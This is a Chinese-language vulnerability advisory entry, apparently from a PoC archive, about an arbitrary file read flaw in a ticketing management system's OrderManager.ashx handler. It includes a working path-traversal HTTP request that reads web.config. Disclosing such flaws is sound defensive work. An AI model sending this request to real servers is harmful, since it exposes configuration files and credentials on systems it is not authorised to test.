---
title: 中成科信票务管理系统 OrderManager.ashx 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件或目录访问
vendor: ''
product: 中城科信票务管理平台
published: '2025-10-23'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1981237581689524224
biupoc_url: https://poc.biu.life/ti/aj4HO8uOouaRkQf-LDiSg1pop7lM0PP975xz39c6cPeEwM2lTjKIjRZylEjZZnDdi0GBwCQNZO2B8cA2XdnqNyDmVZbbxPDWn71EisNpBWGDEjrRWAV68vjSwYrL9lgvu028xA
references:
- https://cn-sec.com/archives/4651723.html
- https://www.ddpoc.com/DVB-2026-11177.html
- https://ddpoc.com/
- https://github.com/eeeeeeeeee-code/POC
---

# 中成科信票务管理系统 OrderManager.ashx 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aj4HO8uOouaRkQf-LDiSg1pop7lM0PP975xz39c6cPeEwM2lTjKIjRZylEjZZnDdi0GBwCQNZO2B8cA2XdnqNyDmVZbbxPDWn71EisNpBWGDEjrRWAV68vjSwYrL9lgvu028xA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件或目录访问
- **影响产品**：中城科信票务管理平台
- **收录日期**：2025-10-23
- **PoC 状态**：Public

## 描述

中成科信票务管理系统 OrderManager.ashx 任意文件读取漏洞

## PoC

```http
GET /SystemManager/OrderManager/OrderManager.ashx?Method=DownTemplate&fileName=../../web.config HTTP/1.1
```

独立文件：[`pocs/2025/2025_中成科信票务管理系统-ordermanager-ashx-任意文件读取漏洞.http`](../../pocs/2025/2025_中成科信票务管理系统-ordermanager-ashx-任意文件读取漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1981237581689524224
- https://cn-sec.com/archives/4651723.html
- https://www.ddpoc.com/DVB-2026-11177.html
- https://ddpoc.com/
- https://github.com/eeeeeeeeee-code/POC
